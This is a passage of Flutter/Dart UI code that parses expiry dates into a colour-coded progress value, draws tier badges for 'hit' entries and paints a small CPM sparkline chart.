    if (expiry == null || expiry.isEmpty || expiry == 'Inconnu') return 0;
    if (expiry == 'Unlimited') return 1.0;
    final clean = expiry.replaceAll(RegExp(r'[^\d/\-]'), '').trim();
    DateTime? dt = DateTime.tryParse(clean);
    if (dt == null) {
      final parts = clean.split(RegExp(r'[/\-]'));
      if (parts.length == 3) {
        if (parts[0].length == 4) dt = DateTime.tryParse('${parts[0]}-${parts[1]}-${parts[2]}');
        else dt = DateTime.tryParse('${parts[2]}-${parts[1]}-${parts[0]}');
      }
    }
    if (dt == null) return 0;
    final days = dt.difference(DateTime.now()).inDays;
    if (days <= 0) return 0.0;
    return (days / 365).clamp(0.0, 1.0);
  }

  Color _expiryColor(double p) {
    if (p >= 0.5) return Colors.greenAccent;
    if (p >= 0.25) return Colors.amberAccent;
    if (p >= 0.08) return Colors.orangeAccent;
    return Colors.redAccent;
  }

  List<Widget> _tierBadgeWidgets(Map<String, dynamic> hit) {
    final t = _hitTier(hit);
    if (t.label.isEmpty) return [];
    final c = t.color;
    return [
      const SizedBox(width: 6),
      Container(
        padding: const EdgeInsets.symmetric(horizontal: 5, vertical: 2),
        decoration: BoxDecoration(
          color: c.withValues(alpha: 0.14),
          borderRadius: BorderRadius.circular(3),
          border: Border.all(color: c.withValues(alpha: 0.5), width: 0.8),
        ),
        child: Row(mainAxisSize: MainAxisSize.min, children: [
          Container(width: 5, height: 5, decoration: BoxDecoration(
            shape: BoxShape.circle, color: c,
            boxShadow: [BoxShadow(color: c.withValues(alpha: 0.6), blurRadius: 3)],
          )),
          const SizedBox(width: 3),
          Text(t.label, style: TextStyle(color: c, fontSize: 9, fontWeight: FontWeight.bold)),
        ]),
      ),
    ];
  }
}

// ── Sparkline CPM ───────────────────────────────────────────────
class _CpmSparkline extends StatelessWidget {
  final List<int> history;
  const _CpmSparkline({required this.history});

  @override
  Widget build(BuildContext context) {
    if (history.length < 2) return const SizedBox(width: 80, height: 32);
    return SizedBox(
      width: 80,
      height: 32,
      child: CustomPaint(painter: _SparklinePainter(List.from(history))),
    );
  }
}

class _SparklinePainter extends CustomPainter {
  final List<int> data;
  _SparklinePainter(this.data);

  @override
  void paint(Canvas canvas, Size size) {
    if (data.length < 2) return;
    final maxVal = data.reduce(max).toDouble();
    if (maxVal == 0) return;
    final linePaint = Paint()
      ..color = Colors.cyanAccent
      ..strokeWidth = 1.5
      ..style = PaintingStyle.stroke;
    final fillPaint = Paint()
      ..color = Colors.cyanAccent.withValues(alpha: 0.12)
      ..style = PaintingStyle.fill;

    final path = Path();
    for (int i = 0; i < data.length; i++) {
      final x = (i / (data.length - 1)) * size.width;
      final y = size.height - (data[i] / maxVal) * size.height;
      if (i == 0) path.moveTo(x, y); else path.lineTo(x, y);
    }
    final fillPath = Path.from(path)
      ..lineTo(size.width, size.height)
      ..lineTo(0, size.height)
      ..close();
    canvas.drawPath(fillPath, fillPaint);
    canvas.drawPath(path, linePaint);
  }

  @override
  bool shouldRepaint(_SparklinePainter old) => true;
}
